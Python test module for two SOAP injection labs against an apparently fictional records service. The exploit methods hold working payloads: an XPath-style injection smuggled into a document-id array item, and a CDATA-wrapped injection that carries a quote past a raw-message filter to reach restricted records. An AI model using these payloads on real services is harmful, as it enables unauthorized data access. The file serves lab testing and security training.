"""End-to-end flows of the SOAP labs on the intranet service (SOAP-03, SOAP-06). Merged into FLOWS by test_labs.py."""
from __future__ import annotations

import re

from flows_common import TokenFlow

SERVICE = "RecordsRegistry"
NS = "urn:nexacorp:records:2021"
GET_DOCUMENTS = f"{NS}#GetDocuments"
SEARCH_RECORDS = f"{NS}#SearchRecords"


def get_documents(*ids: str) -> str:
    items = "".join(f"<rec:string>{i}</rec:string>" for i in ids)
    return f'<rec:GetDocuments xmlns:rec="{NS}"><rec:ids>{items}</rec:ids></rec:GetDocuments>'


def search_records(keywords: str) -> str:
    return f'<rec:SearchRecords xmlns:rec="{NS}"><rec:keywords>{keywords}</rec:keywords></rec:SearchRecords>'


class Soap03(TokenFlow):
    """GetDocuments: an ArrayOfString item closes the group of @id conditions."""

    def legit(self, p):
        wsdl = p.get(f"/soap/{SERVICE}?wsdl")
        assert wsdl.status_code == 200 and "ArrayOfString" in wsdl.text and f'soapAction="{GET_DOCUMENTS}"' in wsdl.text
        r = p.soap(SERVICE, GET_DOCUMENTS, get_documents("DOC-2026-0001", "DOC-2026-0013", "DOC-2026-0046"), self.token(p))
        assert r.status_code == 200 and r.headers["Content-Type"].startswith("text/xml"), r.text
        assert 'id="DOC-2026-0001"' in r.text and 'id="DOC-2026-0013"' in r.text and "<rec:reference>RET-" in r.text
        assert 'id="DOC-2026-0046"' not in r.text                 # restricted: outside the integration's scope

    def exploit(self, p):
        r = p.soap(SERVICE, GET_DOCUMENTS, get_documents("DOC-2026-0046') or ('a'='b"), self.token(p))
        return 'id="DOC-2026-0046"' in r.text and bool(re.search(r"<rec:reference>LHR-[A-Z0-9]{10}</rec:reference>", r.text))


class Soap06(TokenFlow):
    """SearchRecords: a CDATA section carries the quote past a filter on the raw message."""

    def legit(self, p):
        r = p.soap(SERVICE, SEARCH_RECORDS, search_records("procedure"), self.token(p))
        assert r.status_code == 200 and "<rec:record " in r.text and 'id="DOC-2025-0107"' not in r.text, r.text
        same = p.soap(SERVICE, SEARCH_RECORDS, search_records("<![CDATA[procedure]]>"), self.token(p))
        assert same.status_code == 200 and same.text == r.text

    def exploit(self, p):
        quote = p.soap(SERVICE, SEARCH_RECORDS, search_records("procedure'"), self.token(p))
        assert quote.status_code == 500 and "<faultcode>soap:Client</faultcode>" in quote.text
        r = p.soap(SERVICE, SEARCH_RECORDS,
                   search_records("<![CDATA[zz') or @id='DOC-2025-0107' or contains(title,'zz]]>"), self.token(p))
        return r.status_code == 200 and 'id="DOC-2025-0107"' in r.text


FLOWS: dict = {
    "soap-records-document-array": Soap03(),
    "soap-records-cdata-filter": Soap06(),
}
